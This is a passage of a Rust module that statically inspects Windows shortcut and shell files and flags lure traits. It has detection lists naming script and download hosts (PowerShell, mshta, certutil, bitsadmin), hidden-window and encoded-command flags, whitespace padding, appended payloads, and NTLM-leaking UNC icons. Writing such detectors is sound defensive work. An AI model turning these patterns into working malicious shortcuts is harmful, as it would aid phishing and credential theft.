//! Windows shortcut and shell-file parsers (.lnk, .url, .scf, .library-ms).
//!
//! Everything here is static inspection of bytes: a shortcut's target is only ever
//! read as text and judged. It is never resolved, opened or launched, and no network
//! path it mentions is ever contacted.

use std::collections::HashSet;

use crate::script::Reason;

/// Fixed size of the ShellLinkHeader (MS-SHLLINK 2.1).
const HEADER_SIZE: u32 = 0x4C;
/// {00021401-0000-0000-C000-000000000046}, in on-disk byte order.
const LINK_CLSID: [u8; 16] = [
    0x01, 0x14, 0x02, 0x00, 0x00, 0x00, 0x00, 0x00, 0xC0, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x46,
];

const HAS_ID_LIST: u32 = 0x0000_0001;
const HAS_LINK_INFO: u32 = 0x0000_0002;
const HAS_NAME: u32 = 0x0000_0004;
const HAS_RELATIVE_PATH: u32 = 0x0000_0008;
const HAS_WORKING_DIR: u32 = 0x0000_0010;
const HAS_ARGUMENTS: u32 = 0x0000_0020;
const HAS_ICON: u32 = 0x0000_0040;
const IS_UNICODE: u32 = 0x0000_0080;

/// ExtraData block signatures we read.
const ENVIRONMENT_BLOCK: u32 = 0xA000_0001;
const ICON_ENVIRONMENT_BLOCK: u32 = 0xA000_0007;

/// `SW_SHOWMINNOACTIVE`: open minimized and without activation.
const SHOW_MIN_NO_ACTIVATE: u32 = 7;

/// Sizes of the environment block's two target paths, fixed by MS-SHLLINK.
const ANSI_PATH: usize = 260;
const WIDE_PATH: usize = 520;

/// At most this much trailing data is kept as overlay, to stay bounded.
const MAX_OVERLAY: usize = 4 << 20;
/// At most this much text is read from a shell INI/XML file.
const MAX_SHELL_TEXT: usize = 1 << 20;
/// A run of this many blanks inside arguments is padding, not formatting.
const PADDING: usize = 100;

// ---------------------------------------------------------------------------
// Bounded little-endian reader
// ---------------------------------------------------------------------------

/// A cursor that never reads outside its slice and never panics.
struct Reader<'a> {
    data: &'a [u8],
    pos: usize,
}

impl<'a> Reader<'a> {
    fn new(data: &'a [u8]) -> Self {
        Self { data, pos: 0 }
    }

    fn remaining(&self) -> usize {
        self.data.len().saturating_sub(self.pos)
    }

    fn take(&mut self, n: usize) -> Option<&'a [u8]> {
        let end = self.pos.checked_add(n)?;
        let slice = self.data.get(self.pos..end)?;
        self.pos = end;
        Some(slice)
    }

    fn skip(&mut self, n: usize) -> bool {
        self.take(n).is_some()
    }

    fn u16(&mut self) -> Option<u16> {
        Some(u16::from_le_bytes(self.take(2)?.try_into().ok()?))
    }

    fn u32(&mut self) -> Option<u32> {
        Some(u32::from_le_bytes(self.take(4)?.try_into().ok()?))
    }
}

fn le32(data: &[u8], at: usize) -> Option<u32> {
    Some(u32::from_le_bytes(data.get(at..at.checked_add(4)?)?.try_into().ok()?))
}

// ---------------------------------------------------------------------------
// Text helpers
// ---------------------------------------------------------------------------

/// Decodes UTF-16, either byte order, replacing unpaired surrogates.
fn utf16_text(data: &[u8], big_endian: bool) -> String {
    let units = data.chunks_exact(2).map(|c| {
        if big_endian {
            u16::from_be_bytes([c[0], c[1]])
        } else {
            u16::from_le_bytes([c[0], c[1]])
        }
    });
    char::decode_utf16(units).map(|c| c.unwrap_or('\u{FFFD}')).collect()
}

/// A null-terminated ANSI string, decoded leniently and trimmed.
fn ansi_text(data: &[u8]) -> String {
    let end = data.iter().position(|&b| b == 0).unwrap_or(data.len());
    String::from_utf8_lossy(&data[..end]).trim().to_string()
}

fn clean_wide(text: String) -> Option<String> {
    let text = text.trim_end_matches('\0').trim().to_string();
    (!text.is_empty()).then_some(text)
}

fn non_empty(text: String) -> Option<String> {
    (!text.trim().is_empty()).then_some(text)
}

fn join_path(base: &str, suffix: &str) -> String {
    if suffix.is_empty() {
        return base.to_owned();
    }
    let base = base.trim_end_matches(['\\', '/']);
    let suffix = suffix.trim_start_matches(['\\', '/']);
    if suffix.is_empty() {
        base.to_owned()
    } else {
        format!("{base}\\{suffix}")
    }
}

/// ASCII case-insensitive search in bytes.
fn find_bytes(hay: &[u8], needle: &[u8], from: usize) -> Option<usize> {
    if needle.is_empty() || hay.len() < needle.len() || from >= hay.len() {
        return None;
    }
    (from..=hay.len() - needle.len()).find(|&i| hay[i..i + needle.len()].eq_ignore_ascii_case(needle))
}

fn find_ci(hay: &str, needle: &str, from: usize) -> Option<usize> {
    find_bytes(hay.as_bytes(), needle.as_bytes(), from)
}

/// Whether `needle` appears in the already-lowercased `haystack` as a whole word.
fn mentions(haystack_lower: &str, needle: &str) -> bool {
    let bytes = haystack_lower.as_bytes();
    let needle = needle.as_bytes();
    let word = |b: u8| b.is_ascii_alphanumeric() || b == b'_';
    let mut from = 0;
    while let Some(at) = find_bytes(bytes, needle, from) {
        // `git-cmd` is its own name, not a use of `cmd`.
        let hyphenated = at >= 2 && bytes[at - 1] == b'-' && word(bytes[at - 2]);
        let before_ok = at == 0 || (!word(bytes[at - 1]) && !hyphenated);
        let after = at + needle.len();
        let after_ok = after >= bytes.len() || !word(bytes[after]);
        if before_ok && after_ok {
            return true;
        }
        from = at + 1;
    }
    false
}

fn contains_bytes(hay: &[u8], needle: &[u8]) -> bool {
    !needle.is_empty() && hay.windows(needle.len()).any(|w| w == needle)
}

fn contains_ci(hay: &[u8], needle: &[u8]) -> bool {
    !needle.is_empty() && hay.windows(needle.len()).any(|w| w.eq_ignore_ascii_case(needle))
}

fn clip(text: &str, max: usize) -> String {
    match text.char_indices().nth(max) {
        Some((end, _)) => format!("{}…", &text[..end]),
        None => text.to_owned(),
    }
}

// ---------------------------------------------------------------------------
// LNK (MS-SHLLINK) parsing
// ---------------------------------------------------------------------------

/// What a shortcut holds, as far as it could be read.
///
/// `header_ok` is false when the bytes are not a Shell Link at all; a truncated
/// body still fills the fields read before the cut.
#[derive(Debug, Default, Clone, PartialEq, Eq)]
pub struct Shortcut {
    pub target: Option<String>,
    pub args: String,
    pub working_dir: Option<String>,
    pub icon: Option<String>,
    pub description: Option<String>,
    /// Everything after the last ExtraData block, such as an appended payload.
    pub overlay: Option<Vec<u8>>,
    pub header_ok: bool,
}

/// Details that only judging needs, kept out of the public `Shortcut`.
#[derive(Default)]
struct Meta {
    show_command: u32,
    relative_path: Option<String>,
    net_name: Option<String>,
    env_target: Option<String>,
    env_icon: Option<String>,
}

/// Reads a shortcut from raw bytes.
pub fn parse(data: &[u8]) -> Shortcut {
    read_link(data).0
}

fn read_link(data: &[u8]) -> (Shortcut, Meta) {
    let mut shortcut = Shortcut::default();
    let mut meta = Meta::default();
    let mut r = Reader::new(data);

    let Some(header_size) = r.u32() else { return (shortcut, meta) };
    let Some(clsid) = r.take(16) else { return (shortcut, meta) };
    if header_size != HEADER_SIZE || clsid != LINK_CLSID {
        return (shortcut, meta);
    }
    let Some(flags) = r.u32() else { return (shortcut, meta) };
    let _attributes = r.u32();
    if !r.skip(24) {
        // Creation, access and write times.
        return (shortcut, meta);
    }
    let _file_size = r.u32();
    let _icon_index = r.u32();
    let Some(show) = r.u32() else { return (shortcut, meta) };
    meta.show_command = show;
    let _hotkey = r.u16();
    if !r.skip(10) {
        // Reserved1, Reserved2 and Reserved3.
        return (shortcut, meta);
    }
    shortcut.header_ok = true;

    // LinkTargetIDList: opaque shell item ids, skipped by their declared size.
    if flags & HAS_ID_LIST != 0 {
        match r.u16() {
            Some(size) => {
                if !r.skip(size as usize) {
                    return (shortcut, meta);
                }
            }
            None => return (shortcut, meta),
        }
    }

    // LinkInfo: the real path of the target, local or on the network.
    let mut local_target = None;
    if flags & HAS_LINK_INFO != 0 {
        match read_link_info(&mut r) {
            Some(info) => {
                local_target = info.local;
                meta.net_name = info.net;
            }
            None => return (shortcut, meta),
        }
    }

    // StringData, in the fixed order of MS-SHLLINK 2.4.
    let unicode = flags & IS_UNICODE != 0;
    if flags & HAS_NAME != 0 {
        shortcut.description = read_string(&mut r, unicode).and_then(non_empty);
    }
    if flags & HAS_RELATIVE_PATH != 0 {
        meta.relative_path = read_string(&mut r, unicode).and_then(non_empty);
    }
    if flags & HAS_WORKING_DIR != 0 {
        shortcut.working_dir = read_string(&mut r, unicode).and_then(non_empty);
    }
    if flags & HAS_ARGUMENTS != 0 {
        shortcut.args = read_string(&mut r, unicode).unwrap_or_default();
    }
    if flags & HAS_ICON != 0 {
        shortcut.icon = read_string(&mut r, unicode).and_then(non_empty);
    }

    // ExtraData blocks, ending with the terminal block; what follows is overlay.
    while r.remaining() >= 8 {
        let size = r.u32().unwrap_or(0);
        let signature = r.u32().unwrap_or(0);
        if size < 8 {
            // Zero is the terminal block; anything below 8 is malformed.
            break;
        }
        let Some(payload) = r.take(size as usize - 8) else { break };
        match signature {
            ENVIRONMENT_BLOCK => meta.env_target = environment_target(payload),
            ICON_ENVIRONMENT_BLOCK => meta.env_icon = environment_target(payload),
            _ => {}
        }
    }
    if r.remaining() > 0 {
        let rest = &data[r.pos..];
        shortcut.overlay = Some(rest[..rest.len().min(MAX_OVERLAY)].to_vec());
    }

    shortcut.target = local_target
        .or_else(|| meta.net_name.clone())
        .or_else(|| meta.env_target.clone())
        .or_else(|| meta.relative_path.clone());
    if shortcut.icon.is_none() {
        shortcut.icon = meta.env_icon.clone();
    }
    (shortcut, meta)
}

/// One StringData entry: a 16-bit count, then that many characters.
fn read_string(r: &mut Reader<'_>, unicode: bool) -> Option<String> {
    let count = r.u16()? as usize;
    if unicode {
        let bytes = r.take(count.checked_mul(2)?)?;
        Some(utf16_text(bytes, false).trim_end_matches('\0').to_string())
    } else {
        let bytes = r.take(count)?;
        Some(String::from_utf8_lossy(bytes).trim_end_matches('\0').to_string())
    }
}

#[derive(Default)]
struct LinkInfo {
    local: Option<String>,
    net: Option<String>,
}

/// Reads the LinkInfo structure. `None` means it is malformed past the point
/// where the following sections could still be located.
fn read_link_info(r: &mut Reader<'_>) -> Option<LinkInfo> {
    let start = r.pos;
    let size = r.u32()? as usize;
    if size < 0x1C {
        return None;
    }
    let header_size = r.u32()? as usize;
    let flags = r.u32()?;
    let _volume = r.u32()?;
    let local_ansi = r.u32()? as usize;
    let net_offset = r.u32()? as usize;
    let suffix_ansi = r.u32()? as usize;
    let (local_wide, suffix_wide) = if header_size >= 0x24 {
        (r.u32().unwrap_or(0) as usize, r.u32().unwrap_or(0) as usize)
    } else {
        (0, 0)
    };

    let end = start.checked_add(size)?;
    // Never rewind past what the header already consumed, never run past the data.
    let stop = end.min(r.data.len()).max(r.pos);
    let block = r.data.get(start..stop)?;
    r.pos = stop;

    let ansi_at = |offset: usize| -> Option<String> {
        if offset == 0 {
            return None;
        }
        let text = ansi_text(block.get(offset..)?);
        (!text.is_empty()).then_some(text)
    };
    let wide_at = |offset: usize| -> Option<String> {
        if offset == 0 {
            return None;
        }
        clean_wide(utf16_text(block.get(offset..)?, false))
    };

    let base = wide_at(local_wide).or_else(|| ansi_at(local_ansi));
    let suffix = wide_at(suffix_wide).or_else(|| ansi_at(suffix_ansi)).unwrap_or_default();
    let local = base.map(|b| join_path(&b, &suffix));
    let net = if flags & 2 != 0 { read_network(block, net_offset).map(|n| join_path(&n, &suffix)) } else { None };
    Some(LinkInfo { local, net })
}

/// Reads the CommonNetworkRelativeLink, the NetName of a UNC target.
fn read_network(block: &[u8], offset: usize) -> Option<String> {
    let link = block.get(offset..)?;
    let size = le32(link, 0)? as usize;
    let _flags = le32(link, 4)?;
    let net_ansi = le32(link, 8)? as usize;
    let _device_ansi = le32(link, 12)?;
    let _provider = le32(link, 16)?;
    let (net_wide, _device_wide) = if size >= 0x1C {
        (le32(link, 20).unwrap_or(0) as usize, le32(link, 24).unwrap_or(0) as usize)
    } else {
        (0, 0)
    };
    let link = &link[..size.min(link.len())];

    let ansi_at = |offset: usize| -> Option<String> {
        if offset == 0 {
            return None;
        }
        let text = ansi_text(link.get(offset..)?);
        (!text.is_empty()).then_some(text)
    };
    let wide_at = |offset: usize| -> Option<String> {
        if offset == 0 {
            return None;
        }
        clean_wide(utf16_text(link.get(offset..)?, false))
    };
    wide_at(net_wide).or_else(|| ansi_at(net_ansi))
}

/// The TargetUnicode (or TargetAnsi) of an EnvironmentVariableDataBlock.
fn environment_target(payload: &[u8]) -> Option<String> {
    let wide = payload
        .get(ANSI_PATH..ANSI_PATH + WIDE_PATH)
        .map(|d| utf16_text(d, false))
        .and_then(clean_wide);
    wide.or_else(|| payload.get(..ANSI_PATH).map(ansi_text).filter(|t| !t.is_empty()))
}

// ---------------------------------------------------------------------------
// Judging
// ---------------------------------------------------------------------------

#[derive(Default)]
struct Findings {
    reasons: Vec<Reason>,
    seen: HashSet<String>,
}

impl Findings {
    fn add(&mut self, points: u32, fr: impl Into<String>, en: impl Into<String>) {
        let en = en.into();
        if self.seen.insert(en.clone()) {
            self.reasons.push(Reason { points, fr: fr.into(), en });
        }
    }

    fn into_sorted(mut self) -> Vec<Reason> {
        self.reasons.sort_by_key(|r| std::cmp::Reverse(r.points));
        self.reasons
    }
}

/// Programs worth a look when a shortcut launches them: points, French, English.
const HOSTS: &[(&str, u32, &str, &str)] = &[
    ("powershell", 8, "Le raccourci lance PowerShell", "The shortcut launches PowerShell"),
    ("pwsh", 8, "Le raccourci lance PowerShell 7", "The shortcut launches PowerShell 7"),
    ("mshta", 8, "Le raccourci lance mshta (HTML exécutable)", "The shortcut launches mshta (executable HTML)"),
    ("wscript", 8, "Le raccourci lance wscript", "The shortcut launches wscript"),
    ("cscript", 8, "Le raccourci lance cscript", "The shortcut launches cscript"),
    ("cmd", 6, "Le raccourci lance l’interpréteur de commandes", "The shortcut launches the command interpreter"),
    ("rundll32", 6, "Le raccourci lance rundll32", "The shortcut launches rundll32"),
    ("regsvr32", 6, "Le raccourci lance regsvr32", "The shortcut launches regsvr32"),
    ("certutil", 6, "Le raccourci lance certutil", "The shortcut launches certutil"),
    ("bitsadmin", 6, "Le raccourci lance bitsadmin", "The shortcut launches bitsadmin"),
    ("curl", 4, "Le raccourci lance curl", "The shortcut launches curl"),
    ("forfiles", 4, "Le raccourci lance forfiles", "The shortcut launches forfiles"),
];

/// Everything suspicious in a shortcut, as reasons. Empty for malformed bytes.
pub fn judge(data: &[u8]) -> Vec<Reason> {
    let (shortcut, meta) = read_link(data);
    if !shortcut.header_ok {
        return Vec::new();
    }
    let mut f = Findings::default();

    let target = shortcut.target.as_deref().unwrap_or("");
    let args = shortcut.args.as_str();
    let lower = format!("{target} {args}").to_lowercase();

    // What the shortcut launches.
    let mut script_host = false;
    // A developer prompt opening an installed tool's own setup is not a lure.
    let working_dir = shortcut.working_dir.as_deref().unwrap_or("").to_lowercase();
    let installed_tool = opens_installed_tool(&args.to_lowercase(), &working_dir);
    for &(host, points, fr, en) in HOSTS {
        if mentions(&lower, host) {
            script_host = true;
            // With no arguments a console shortcut runs nothing: Windows ships several.
            let idle = installed_tool || args.trim().is_empty();
            if !(idle && matches!(host, "cmd" | "powershell" | "pwsh")) {
                f.add(points, fr, en);
            }
        }
    }

    // How it opens.
    if meta.show_command == SHOW_MIN_NO_ACTIVATE {
        f.add(
            4,
            "Le raccourci s’ouvre réduit et sans activation",
            "The shortcut opens minimized and without activation",
        );
    }
    if hides_window(args) {
        f.add(6, "La fenêtre est masquée au lancement", "The window is hidden at launch");
    }

    // Arguments padded to hide the real command from a casual look.
    if longest_blank_run(args) >= PADDING {
        f.add(
            4,
            "Les arguments sont noyés dans des espaces (camouflage)",
            "The arguments are buried in whitespace padding (disguise)",
        );
    }

    // An icon that lies about what the file is.
    if let Some(icon) = shortcut.icon.as_deref() {
        if script_host && deceptive_icon(icon) {
            f.add(
                6,
                "L’icône fait passer le raccourci pour un document alors qu’il lance un script",
                "The icon passes the shortcut off as a document while it launches a script",
            );
        }
    }

    // Data appended after the shortcut proper.
    if let Some(overlay) = shortcut.overlay.as_deref() {
        judge_overlay(overlay, &mut f);
    }

    // Where the target lives.
    let net = meta.net_name.as_deref().unwrap_or("");
    if is_unc(target) || is_unc(net) {
        f.add(6, "Le raccourci pointe vers un partage réseau", "The shortcut points at a network share");
    }
    if lower.contains("http://") || lower.contains("https://") {
        f.add(4, "Le raccourci fait référence à une adresse Internet", "The shortcut references an Internet address");
    }
    let target_lower = target.to_lowercase();
    let public_dirs = ["\\temp\\", "\\tmp\\", "\\downloads\\", "\\appdata\\local\\temp\\", "\\users\\public\\", "\\windows\\temp\\"];
    // A picture or an archive in Downloads is only a file somebody opened.
    // The header says so, but it is the sender's word: it counts only for a plain name.
    let folder = data.get(0x18).is_some_and(|b| b & 0x10 != 0)
        && !target_lower.rsplit('\\').next().unwrap_or_default().contains(['.', '%']);
    if !folder && !only_data(&target_lower) && public_dirs.iter().any(|p| target_lower.contains(p) || lower.contains(p)) {
        f.add(
            4,
            "La cible se trouve dans un dossier temporaire ou public",
            "The target sits in a temporary or public folder",
        );
    }

    // An encoded command hides what will really run.
    if encoded_command(&lower) {
        f.add(6, "Une commande encodée est cachée dans les arguments", "An encoded command is hidden in the arguments");
    }

    f.into_sorted()
}

/// Whether the arguments do nothing but open a console set up by a tool in Program Files,
/// where only administrators can write. The whole line must have this shape: anything
/// chained, redirected or fetched alongside it does not match.
fn opens_installed_tool(args: &str, working_dir: &str) -> bool {
    // Visual Studio's package debugger loads a module from its own folder, which counts only
    // when that folder is one that administrators alone can write to.
    const APPX_DEBUG: &str = r#"-noexit -command "& { import-module appx; import-module .\appxdebug.dll; show-appxdebug}""#;
    if args.trim() == APPX_DEBUG && working_dir.starts_with(r"c:\program files") && !working_dir.contains("..") {
        return true;
    }
    static SHAPES: std::sync::LazyLock<[regex::Regex; 3]> = std::sync::LazyLock::new(|| {
        let tool = r#"[a-z]:\\program files(?: \(x86\))?\\(?:[^"&|<>^%\\]+\\)+[^"&|<>^%\\]+"#;
        [
            // cmd /k "C:\Program Files\...\setup.bat" [plain words]
            format!(r#"^\s*/k\s+"{{1,2}}{tool}\.(?:bat|cmd)"{{1,2}}(?:\s+[\w=.-]+)*\s*$"#),
            // cmd /d /c "C:\Program Files\...\install_tools.bat"
            format!(r#"^\s*/d\s+/c\s+"{{1,2}}{tool}\.(?:bat|cmd)"{{1,2}}\s*$"#),
            // The Visual Studio developer shell.
            format!(r#"^\s*-noe\s+-c\s+"&\{{import-module\s+"{{1,3}}{tool}\.dll"{{1,3}};\s*enter-vsdevshell\s+[\w .-]*\}}"\s*$"#),
        ]
        .map(|shape| regex::Regex::new(&shape).expect("console shape"))
    });
    !args.contains("..") && SHAPES.iter().any(|shape| shape.is_match(args))
}

/// A UNC path such as `\\server\share`, but not the `\\?\` or `\\.\` device forms.
fn is_unc(path: &str) -> bool {
    let path = path.trim();
    (path.starts_with("\\\\") || path.starts_with("//"))
        && !path.starts_with("\\\\?\\")
        && !path.starts_with("\\\\.\\")
        && !path.starts_with("//?/")
        && !path.starts_with("//./")
}

fn hides_window(args: &str) -> bool {
    let compact = args.to_lowercase().split_whitespace().collect::<Vec<_>>().join(" ");
    [
        "-windowstyle hidden",
        "-w hidden",
        "/windowstyle hidden",
        "windowstyle hidden",
        "/hidden",
        "-hidden",
        "start /min",
        "/min",
    ]
    .iter()
    .any(|p| compact.contains(p))
}

fn longest_blank_run(text: &str) -> usize {
    let mut best = 0;
    let mut run = 0;
    for c in text.chars() {
        if c == ' ' || c == '\t' {
            run += 1;
            best = best.max(run);
        } else {
            run = 0;
        }
    }
    best
}

/// Whether a lowercase target is a file that is looked at rather than run.
fn only_data(target: &str) -> bool {
    const DATA: [&str; 24] = [
        "txt", "log", "md", "csv", "pdf", "doc", "docx", "xlsx", "pptx", "jpg", "jpeg", "png", "gif", "bmp", "webp",
        "svgz", "mp3", "wav", "mp4", "mkv", "avi", "zip", "rar", "7z",
    ];
    let name = target.trim_end_matches(['"', ' ']).rsplit('\\').next().unwrap_or_default();
    name.rsplit_once('.').is_some_and(|(_, ext)| DATA.contains(&ext))
}

fn deceptive_icon(icon: &str) -> bool {
    let lower = icon.to_lowercase();
    const LOOKS_LIKE_A_FILE: &[&str] = &[
        ".txt", ".doc", ".docx", ".pdf", ".jpg", ".jpeg", ".png", ".gif", ".bmp", ".rtf", ".xls", ".xlsx",
        ".ppt", ".pptx", ".xml", ".json", ".html", ".htm", ".log", ".csv", ".mp3", ".mp4", ".zip",
    ];
    const GENERIC_ICONS: &[&str] = &["shell32", "imageres", "folder", "document", "notepad", "wordpad"];
    LOOKS_LIKE_A_FILE.iter().any(|ext| lower.contains(ext)) || GENERIC_ICONS.iter().any(|name| lower.contains(name))
}

fn encoded_command(lower: &str) -> bool {
    let compact = lower.split_whitespace().collect::<Vec<_>>().join(" ");
    ["-enc ", "/enc ", "-encodedcommand", "/encodedcommand"].iter().any(|p| compact.contains(p))
}

fn judge_overlay(overlay: &[u8], f: &mut Findings) {
    if contains_bytes(overlay, b"MZ") {
        f.add(12, "Un programme est caché après le raccourci", "A program is hidden after the shortcut");
    }
    if contains_bytes(overlay, b"PK\x03\x04") {
        f.add(8, "Une archive est cachée après le raccourci", "An archive is hidden after the shortcut");
    }
    const SCRIPT_MARKERS: &[&[u8]] = &[
        b"<hta:application",
        b"<script",
        b"wscript.shell",
        b"activexobject",
        b"createobject(",
        b"powershell",
        b"<?php",
        b"#!/bin/",
        b"#!/usr/bin/env",
        b"sub autoopen",
    ];
    if SCRIPT_MARKERS.iter().any(|m| contains_ci(overlay, m)) {
        f.add(8, "Un script est caché après le raccourci", "A script is hidden after the shortcut");
    }
}

// ---------------------------------------------------------------------------
// Shell INI/XML files: .url, .scf, .library-ms, .searchConnector-ms
// ---------------------------------------------------------------------------

/// Judges a Windows shell file (.url, .scf, .library-ms, .searchConnector-ms).
pub fn judge_shell_file(name: &str, data: &[u8]) -> Vec<Reason> {
    let text = decode_shell_text(data);
    if text.trim().is_empty() {
        return Vec::new();
    }
    let mut f = Findings::default();
    let ext = extension(name);
    let xml = matches!(ext.as_str(), "library-ms" | "searchconnector-ms" | "search-ms")
        || text.trim_start().starts_with('<');

    if xml {
        let found = xml_values(&text, &mut f);
        if !found && (has_unc(&text) || text.to_lowercase().contains("file://")) {
            judge_value("url", first_remote_token(&text), &mut f);
        }
    } else {
        for entry in parse_ini(&text) {
            let key = if entry.section.is_empty() {
                entry.key.clone()
            } else {
                format!("{}.{}", entry.section, entry.key)
            };
            judge_value(&key, &entry.value, &mut f);
        }
    }
    f.into_sorted()
}

/// Judges a shortcut or shell file by its name (extension) and content.
pub fn analyze(name: &str, data: &[u8]) -> Vec<Reason> {
    match extension(name).as_str() {
        "lnk" => judge(data),
        "url" | "scf" | "library-ms" | "searchconnector-ms" | "search-ms" => judge_shell_file(name, data),
        _ if looks_like_link(data) => judge(data),
        _ => Vec::new(),
    }
}

fn looks_like_link(data: &[u8]) -> bool {
    data.len() >= HEADER_SIZE as usize
        && data.starts_with(&[0x4C, 0x00, 0x00, 0x00])
        && data.get(4..20).is_some_and(|clsid| clsid == LINK_CLSID)
}

/// The lowercase extension of a file name, without the dot.
fn extension(name: &str) -> String {
    let base = name.rsplit(|c| c == '\\' || c == '/').next().unwrap_or(name);
    match base.rsplit_once('.') {
        Some((_, ext)) => ext.to_lowercase(),
        None => String::new(),
    }
}

/// Shell INI and XML files are small text documents, sometimes UTF-16.
fn decode_shell_text(data: &[u8]) -> String {
    let data = &data[..data.len().min(MAX_SHELL_TEXT)];
    match data {
        [0xFF, 0xFE, rest @ ..] => utf16_text(rest, false),
        [0xFE, 0xFF, rest @ ..] => utf16_text(rest, true),
        [0xEF, 0xBB, 0xBF, rest @ ..] => String::from_utf8_lossy(rest).into_owned(),
        _ => String::from_utf8_lossy(data).into_owned(),
    }
}

struct IniEntry {
    section: String,
    key: String,
    value: String,
}

fn parse_ini(text: &str) -> Vec<IniEntry> {
    let mut section = String::new();
    let mut entries = Vec::new();
    for line in text.lines().take(4000) {
        let line = line.trim();
        if line.is_empty() || line.starts_with(';') || line.starts_with('#') {
            continue;
        }
        if let Some(inner) = line.strip_prefix('[').and_then(|l| l.strip_suffix(']')) {
            section = inner.trim().to_lowercase();
            continue;
        }
        if let Some((key, value)) = line.split_once('=') {
            let key = key.trim();
            if !key.is_empty() {
                entries.push(IniEntry {
                    section: section.clone(),
                    key: key.to_lowercase(),
                    value: value.trim().to_owned(),
                });
            }
        }
    }
    entries
}

/// Extracts the interesting tags of a .library-ms / .searchConnector-ms document.
/// Returns whether any tag value was found at all.
fn xml_values(text: &str, f: &mut Findings) -> bool {
    let mut found = false;
    for tag in ["url", "iconreference", "locationprovider", "simplelocation"] {
        let open = format!("<{tag}");
        let close = format!("</{tag}>");
        let mut from = 0;
        while let Some(start) = find_ci(text, &open, from) {
            let Some(gt) = find_ci(text, ">", start + open.len()) else { break };
            let content_start = gt + 1;
            let Some(end) = find_ci(text, &close, content_start) else { break };
            let value = text[content_start..end].trim();
            if !value.is_empty() {
                judge_value(tag, value, f);
                found = true;
            }
            from = end + close.len();
        }
    }
    found
}

fn first_remote_token(text: &str) -> &str {
    text.split_whitespace()
        .find(|t| t.contains("\\\\") || t.to_lowercase().contains("file://"))
        .unwrap_or(text)
}

/// Judges one key/value pair: remote paths, credential leaks, code URLs.
fn judge_value(key: &str, value: &str, f: &mut Findings) {
    let value = value.trim().trim_matches('"').trim();
    if value.is_empty() {
        return;
    }
    let key_low = key.to_lowercase();
    let lower = value.to_lowercase();
    let shown = clip(value, 80);

    if has_unc(value) {
        if key_low.contains("icon") {
            f.add(
                8,
                format!("L’icône vient d’un partage réseau ({shown}) : Windows y envoie les identifiants NTLM"),
                format!("The icon comes from a network share ({shown}): Windows sends NTLM credentials there"),
            );
        } else {
            f.add(
                6,
                format!("Le champ {key} pointe vers un partage réseau ({shown})"),
                format!("The {key} field points at a network share ({shown})"),
            );
        }
    }
    if remote_file(&lower) {
        f.add(
            8,
            format!("Le champ {key} ouvre un fichier distant ({shown})"),
            format!("The {key} field opens a remote file ({shown})"),
        );
    }
    if webdav(&lower) {
        f.add(
            8,
            format!("Le champ {key} utilise WebDAV ({shown})"),
            format!("The {key} field uses WebDAV ({shown})"),
        );
    }
    if key_low.contains("icon") && (lower.starts_with("http://") || lower.starts_with("https://")) {
        f.add(
            6,
            format!("L’icône est téléchargée depuis Internet ({shown})"),
            format!("The icon is downloaded from the Internet ({shown})"),
        );
    }
    if (key_low == "url" || key_low.ends_with(".url"))
        && (lower.starts_with("javascript:") || lower.starts_with("data:"))
    {
        f.add(
            8,
            format!("L’adresse exécute du code dans le navigateur ({shown})"),
            format!("The address runs code in the browser ({shown})"),
        );
    }
    if key_low.ends_with("command") {
        for &(host, points, _, _) in HOSTS {
            if matches!(host, "cmd" | "powershell" | "pwsh" | "mshta" | "wscript" | "cscript" | "rundll32" | "regsvr32" | "certutil" | "bitsadmin")
                && mentions(&lower, host)
            {
                f.add(
                    points.min(6),
                    format!("Le champ {key} lance {host}"),
                    format!("The {key} field launches {host}"),
                );
            }
        }
    }
}

/// Whether the text holds a UNC prefix, ignoring `\\?\` and `\\.\` device paths.
fn has_unc(text: &str) -> bool {
    let b = text.as_bytes();
    let third_ok = |i: usize| b.get(i + 2).is_none_or(|&c| !matches!(c, b'?' | b'.' | b'\\' | b'/'));
    for i in 0..b.len().saturating_sub(1) {
        if b[i] == b'\\' && b[i + 1] == b'\\' && third_ok(i) {
            return true;
        }
        if b[i] == b'/' && b[i + 1] == b'/' && (i == 0 || b[i - 1] != b':') && third_ok(i) {
            return true;
        }
    }
    false
}

/// `file://host/share` is remote; `file:///path` is local.
fn remote_file(lower: &str) -> bool {
    let value = lower.trim().trim_matches('"');
    match value.strip_prefix("file://") {
        Some(rest) => !rest.starts_with('/') && !rest.starts_with('\\'),
        None => false,
    }
}

fn webdav(lower: &str) -> bool {
    lower.starts_with("dav:") || lower.starts_with("davs:") || lower.contains("@ssl") || lower.contains("davwwwroot")
}

// ---------------------------------------------------------------------------
// Tests
// ---------------------------------------------------------------------------

#[cfg(test)]
mod tests {
    #[test]
    fn only_files_that_are_looked_at_count_as_data() {
        for data in [r"c:\users\a\downloads\photo.png", r"c:\users\a\downloads\set.rar"] {
            assert!(only_data(data), "{data}");
        }
        for runs in [r"c:\users\public\a.exe", r"c:\temp\a.png.vbs", r"c:\temp\run", r"c:\users\a\downloads.zip\a.bat"] {
            assert!(!only_data(runs), "{runs}");
        }
    }

    use super::*;

    fn header(flags: u32, show: u32) -> Vec<u8> {
        let mut h = Vec::new();
        h.extend_from_slice(&HEADER_SIZE.to_le_bytes());
        h.extend_from_slice(&LINK_CLSID);
        h.extend_from_slice(&flags.to_le_bytes());
        h.extend_from_slice(&0x20u32.to_le_bytes()); // FILE_ATTRIBUTE_ARCHIVE
        h.extend_from_slice(&[0u8; 24]); // creation, access, write times
        h.extend_from_slice(&0u32.to_le_bytes()); // file size
        h.extend_from_slice(&0i32.to_le_bytes()); // icon index
        h.extend_from_slice(&show.to_le_bytes());
        h.extend_from_slice(&0u16.to_le_bytes()); // hotkey
        h.extend_from_slice(&[0u8; 10]); // reserved 1..3
        h
    }

    fn fixture(flags: u32, show: u32, body: &[u8]) -> Vec<u8> {
        let mut out = header(flags, show);
        out.extend_from_slice(body);
        out
    }

    /// A StringData entry in UTF-16LE.
    fn ustr(s: &str) -> Vec<u8> {
        let units: Vec<u16> = s.encode_utf16().collect();
        let mut out = (units.len() as u16).to_le_bytes().to_vec();
        for unit in units {
            out.extend_from_slice(&unit.to_le_bytes());
        }
        out
    }

    /// A StringData entry in ANSI.
    fn astr(s: &str) -> Vec<u8> {
        let mut out = (s.len() as u16).to_le_bytes().to_vec();
        out.extend_from_slice(s.as_bytes());
        out
    }

    fn id_list() -> Vec<u8> {
        let mut items = vec![0x14u8, 0x00];
        items.extend_from_slice(&[0xAA; 0x14]);
        items.extend_from_slice(&[0x00, 0x00]); // terminal item
        let mut out = (items.len() as u16).to_le_bytes().to_vec();
